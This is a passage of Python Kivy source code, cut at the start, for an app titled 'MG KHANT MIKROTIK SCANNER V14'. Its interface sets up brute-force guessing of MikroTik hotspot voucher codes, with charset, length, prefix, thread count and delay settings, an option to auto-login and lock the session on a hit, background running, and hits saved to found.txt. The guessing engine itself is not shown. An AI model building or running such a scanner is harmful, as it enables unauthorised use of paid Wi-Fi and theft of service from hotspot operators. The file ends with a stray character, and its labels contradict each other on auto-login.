        Color(*border)
        line = Line(rounded_rectangle=(widget.x, widget.y, widget.width, widget.height, dp(radius)), width=1.1)
    def _update(*_):
        rect.pos = widget.pos
        rect.size = widget.size
        line.rounded_rectangle = (widget.x, widget.y, widget.width, widget.height, dp(radius))
    widget.bind(pos=_update, size=_update)
class ScannerUI(BoxLayout):
    def __init__(self, **kwargs):
        super().__init__(orientation="vertical", **kwargs)
        self.tool = VoucherTool()
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self._worker_thread: Optional[threading.Thread] = None
        self._running = False
        self._session_ready = False
        self._tested = 0
        self._limits = 0
        self._errors = 0
        self._status_line = "Ready."
        with self.canvas.before:
            Color(*BG_DARK)
            self._bg = RoundedRectangle(pos=self.pos, size=self.size, radius=[0])
        self.bind(pos=self._sync_bg, size=self._sync_bg)
        self._build_top_bar()
        self._build_body()
        Clock.schedule_interval(self._sync_telemetry, 0.4)
    def _sync_bg(self, *_):
        self._bg.pos = self.pos
        self._bg.size = self.size
    def _build_top_bar(self):
        bar = BoxLayout(size_hint_y=None, height=dp(56), padding=[dp(14), dp(8)])
        with bar.canvas.before:
            Color(*HEADER_BG)
            rect = RoundedRectangle(pos=bar.pos, size=bar.size, radius=[0])
        bar.bind(pos=lambda *_: setattr(rect, "pos", bar.pos), size=lambda *_: setattr(rect, "size", bar.size))
        title = Label(
            text="MG KHANT MIKROTIK SCANNER",
            bold=True,
            font_size="18sp",
            color=TEXT_WHITE,
            halign="left",
            valign="middle",
        )
        title.bind(size=lambda *_: setattr(title, "text_size", title.size))
        bar.add_widget(title)
        self.add_widget(bar)
    def _build_body(self):
        scroll = ScrollView(do_scroll_x=False)
        col = BoxLayout(
            orientation="vertical",
            size_hint_y=None,
            padding=[dp(12), dp(12)],
            spacing=dp(12),
        )
        col.bind(minimum_height=col.setter("height"))
        # 1. Hero card
        hero = BoxLayout(orientation="vertical", size_hint_y=None, height=dp(84), padding=[dp(14), dp(12)], spacing=dp(4))
        style_card(hero)
        hero_title = Label(
            text="MG KHANT MIKROTIK SCANNER V14",
            bold=True,
            font_size="18sp",
            color=TEXT_WHITE,
            halign="left",
            valign="middle",
        )
        hero_title.bind(size=lambda *_: setattr(hero_title, "text_size", hero_title.size))
        hero_sub = Label(
            text="AUTO SESSION // VERIFIED HITS ONLY (NO AUTO-LOGIN)",
            font_size="12sp",
            color=TEXT_CYAN,
            halign="left",
            valign="middle",
        )
        hero_sub.bind(size=lambda *_: setattr(hero_sub, "text_size", hero_sub.size))
        hero.add_widget(hero_title)
        hero.add_widget(hero_sub)
        col.add_widget(hero)
        # 2. Session card
        sess_card = BoxLayout(orientation="vertical", size_hint_y=None, height=dp(116), padding=[dp(14), dp(12)], spacing=dp(10))
        style_card(sess_card)
        self.url_input = TextInput(
            hint_text="http://... or auto-detected gateway URL",
            multiline=False,
            size_hint_y=None,
            height=dp(44),
            background_color=INPUT_BG,
            foreground_color=TEXT_WHITE,
            hint_text_color=TEXT_MUTED,
            padding=[dp(12), dp(11)],
        )
        sess_row = BoxLayout(size_hint_y=None, height=dp(42), spacing=dp(10))
        btn_detect = Button(
            text="DETECT SESSION",
            bold=True,
            size_hint_x=None,
            width=dp(165),
            background_normal="",
            background_color=BLUE_BTN,
            color=TEXT_WHITE,
        )
        btn_detect.bind(on_release=lambda *_: self.detect_session())
        self.lbl_session = Label(
            text="Session: Auto-ready",
            color=TEXT_AMBER,
            halign="left",
            valign="middle",
        )
        self.lbl_session.bind(size=lambda *_: setattr(self.lbl_session, "text_size", self.lbl_session.size))
        sess_row.add_widget(btn_detect)
        sess_row.add_widget(self.lbl_session)
        sess_card.add_widget(self.url_input)
        sess_card.add_widget(sess_row)
        col.add_widget(sess_card)
        # 3. Config & Controls card
        cfg_card = BoxLayout(orientation="vertical", size_hint_y=None, height=dp(360), padding=[dp(14), dp(12)], spacing=dp(10))
        style_card(cfg_card)
        self.charset_spinner = Spinner(
            text="NUM",
            values=("NUM", "UPPER", "LOWER", "MIX_UPPER", "MIX_LOWER"),
            size_hint_y=None,
            height=dp(44),
            background_normal="",
            background_color=INPUT_BG,
            color=TEXT_WHITE,
        )
        cfg_card.add_widget(self.charset_spinner)
        grid = GridLayout(cols=2, spacing=[dp(12), dp(8)], size_hint_y=None, height=dp(124))
        self.length_input = self._field_box(grid, "LENGTH", "6")
        self.prefix_input = self._field_box(grid, "PREFIX", "")
        self.threads_input = self._field_box(grid, "THREADS", "3")
        self.delay_input = self._field_box(grid, "DELAY (ms)", "1800")
        cfg_card.add_widget(grid)
        self.chk_lock = self._check_row(cfg_card, "Auto-login & lock session on hit", active=True)
        self.chk_wakelock = self._check_row(cfg_card, "Background Run (WakeLock ON)", active=True)
        action_row = BoxLayout(size_hint_y=None, height=dp(48), spacing=dp(10))
        self.btn_start = Button(
            text="START SCAN",
            bold=True,
            background_normal="",
            background_color=GREEN_BTN,
            color=TEXT_WHITE,
        )
        self.btn_stop = Button(
            text="STOP",
            bold=True,
            background_normal="",
            background_color=RED_BTN,
            color=TEXT_WHITE,
        )
        self.btn_start.bind(on_release=lambda *_: self.start_scan())
        self.btn_stop.bind(on_release=lambda *_: self.stop_scan())
        action_row.add_widget(self.btn_start)
        action_row.add_widget(self.btn_stop)
        cfg_card.add_widget(action_row)
        col.add_widget(cfg_card)
        # 4. Telemetry card
        tel_card = BoxLayout(orientation="vertical", size_hint_y=None, height=dp(122), padding=[dp(14), dp(12)], spacing=dp(4))
        style_card(tel_card)
        self.lbl_status = Label(text="STATUS: STANDBY", bold=True, color=TEXT_AMBER, halign="left", valign="middle")
        self.lbl_target = Label(text="TARGET: --------", bold=True, color=TEXT_GREEN, halign="left", valign="middle")
        self.lbl_counts = Label(text="Tested: 0 | Limits: 0 | Errors: 0", color=TEXT_WHITE, halign="left", valign="middle")
        self.lbl_log = Label(text="Ready.", color=TEXT_MUTED, halign="left", valign="middle")
        for lbl in (self.lbl_status, self.lbl_target, self.lbl_counts, self.lbl_log):
            lbl.bind(size=lambda *_, l=lbl: setattr(l, "text_size", l.size))
            tel_card.add_widget(lbl)
        col.add_widget(tel_card)
        # 5. Session Engine footer card (no hit list exposed on main screen)
        foot_card = BoxLayout(orientation="vertical", size_hint_y=None, height=dp(106), padding=[dp(14), dp(12)], spacing=dp(8))
        style_card(foot_card, border=TEXT_GREEN)
        top_row = BoxLayout(size_hint_y=None, height=dp(42), spacing=dp(8))
        left_lbl = Label(text="SESSION\nENGINE", bold=True, color=TEXT_GREEN, halign="left", valign="middle")
        left_lbl.bind(size=lambda *_: setattr(left_lbl, "text_size", left_lbl.size))
        btn_valid = Button(text="VALID LIST", bold=True, background_normal="", background_color=BLUE_BTN, color=TEXT_WHITE)
        btn_clear = Button(text="CLEAR", bold=True, background_normal="", background_color=INPUT_BG, color=TEXT_WHITE)
        btn_valid.bind(on_release=lambda *_: self._show_session_info())
        btn_clear.bind(on_release=lambda *_: self._clear_telemetry())
        top_row.add_widget(left_lbl)
        top_row.add_widget(btn_valid)
        top_row.add_widget(btn_clear)
        self.lbl_engine = Label(text="Showing verified hits only (saved to found.txt).", color=TEXT_MUTED, halign="left", valign="middle")
        self.lbl_engine.bind(size=lambda *_: setattr(self.lbl_engine, "text_size", self.lbl_engine.size))
        foot_card.add_widget(top_row)
        foot_card.add_widget(self.lbl_engine)
        col.add_widget(foot_card)
        scroll.add_widget(col)
        self.add_widget(scroll)
    def _field_box(self, parent, title: str, default: str) -> TextInput:
        box = BoxLayout(orientation="vertical", spacing=dp(2))
        lbl = Label(text=title, font_size="11sp", bold=True, color=TEXT_MUTED, size_hint_y=None, height=dp(18), halign="left")
        lbl.bind(size=lambda *_: setattr(lbl, "text_size", lbl.size))
        inp = TextInput(
            text=default,
            multiline=False,
            size_hint_y=None,
            height=dp(40),
            background_color=INPUT_BG,
            foreground_color=TEXT_WHITE,
            padding=[dp(10), dp(9)],
        )
        box.add_widget(lbl)
        box.add_widget(inp)
        parent.add_widget(box)
        return inp
    def _check_row(self, parent, text: str, active: bool = False) -> CheckBox:
        row = BoxLayout(size_hint_y=None, height=dp(28), spacing=dp(6))
        chk = CheckBox(active=active, size_hint_x=None, width=dp(32))
        lbl = Label(text=text, font_size="13sp", color=TEXT_WHITE, halign="left", valign="middle")
        lbl.bind(size=lambda *_: setattr(lbl, "text_size", lbl.size))
        row.add_widget(chk)
        row.add_widget(lbl)
        parent.add_widget(row)
        return chk
    def _apply_config(self):
        mode_map = {"NUM": 1, "UPPER": 2, "LOWER": 3, "MIX_UPPER": 4, "MIX_LOWER": 5}
        Config.CHAR_TYPE_MODE = mode_map.get(self.charset_spinner.text, 1)
        Config.VOUCHER_LENGTH = max(4, min(12, int(self.length_input.text.strip() or "6")))
        Config.PREFIX = self.prefix_input.text.strip()
        Config.SEMAPHORE_LIMIT = max(1, min(16, int(self.threads_input.text.strip() or "3")))
        Config.BATCH_SIZE = Config.SEMAPHORE_LIMIT
        delay_ms = max(100, int(self.delay_input.text.strip() or "1800"))
        Config.DELAY_NORMAL = delay_ms / 1000.0
        Config.CONTINUE_AFTER_HIT = not self.chk_lock.active
        manual_url = self.url_input.text.strip()
        if manual_url:
            Config.LOGIN_URL = manual_url
            self.tool._gateway_locked = True
    def detect_session(self):
        self._apply_config()
        self.lbl_session.text = "Session: Detecting..."
        self.lbl_session.color = TEXT_CYAN
        def _worker():
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            try:
                ok = loop.run_until_complete(self.tool.hard_pre_scan_check())
                Clock.schedule_once(lambda *_: self._on_session_detected(ok), 0)
            finally:
                loop.close()
        threading.Thread(target=_worker, daemon=True).start()
    def _on_session_detected(self, ok: bool):
        self._session_ready = ok
        if Config.LOGIN_URL:
            self.url_input.text = Config.LOGIN_URL
        self.lbl_session.text = "Session: Auto-detected" if ok else "Session: Fallback ready"
        self.lbl_session.color = TEXT_GREEN if ok else TEXT_AMBER
    def start_scan(self):
        if self._running:
            return
        self._apply_config()
        self._running = True
        self.tool.start_scanner()
        self.lbl_status.text = "STATUS: RUNNING"
        self.lbl_status.color = TEXT_GREEN
        self._status_line = "Scanning (verified hits only, no auto-login)..."
        def _worker():
            self._loop = asyncio.new_event_loop()
            asyncio.set_event_loop(self._loop)
            try:
                self._loop.run_until_complete(self.tool.run_configured_scan())
            except Exception as exc:
                self._status_line = f"Error: {exc}"
            finally:
                try:
                    self._loop.run_until_complete(self.tool.flush_tested())
                    self._loop.run_until_complete(self.tool.close_session())
                except Exception:
                    pass
                self._loop.close()
                self._loop = None
                Clock.schedule_once(lambda *_: self._on_scan_finished(), 0)
        self._worker_thread = threading.Thread(target=_worker, daemon=True)
        self._worker_thread.start()
    def stop_scan(self):
        self.tool.stop_scanner()
        self._running = False
        self.lbl_status.text = "STATUS: STOPPED"
        self.lbl_status.color = TEXT_RED
        self._status_line = "Stopped by user."
    def _on_scan_finished(self):
        self._running = False
        if self.tool.apk_ui.state_label == "ONLINE":
            self.lbl_status.text = "STATUS: COMPLETE"
            self.lbl_status.color = TEXT_GREEN
            self._status_line = "Scan finished. Verified hits saved to found.txt."
        else:
            self.lbl_status.text = "STATUS: STANDBY"
            self.lbl_status.color = TEXT_AMBER
    def _sync_telemetry(self, *_):
        ui = self.tool.apk_ui
        target = Config.LOGIN_URL or "--------"
        self.lbl_target.text = f"TARGET: {target}"
        self.lbl_counts.text = f"Tested: {ui.tested_count} | Limits: {self._limits} | Errors: {self._errors}"
        self.lbl_log.text = self._status_line
    def _clear_telemetry(self):
        self._tested = 0
        self._limits = 0
        self._errors = 0
        self._status_line = "Cleared."
        self._sync_telemetry()
    def _show_session_info(self):
        hits = self.tool._hits_list[-25:]
        if hits:
            body = "\n".join(f"{i}. {code}  ({ts})" for i, (code, ts, _) in enumerate(hits, 1))
        else:
            body = "No verified hits captured yet."
        popup = Popup(title="Verified Hits", content=Label(text=body), size_hint=(0.86, 0.55))
        popup.open()
class MgKhantScannerApp(App):
    def build(self):
        Window.clearcolor = BG_DARK
        self.title = "MG KHANT MIKROTIK SCANNER"
        return ScannerUI()
if __name__ == "__main__":
    MgKhantScannerApp().run()y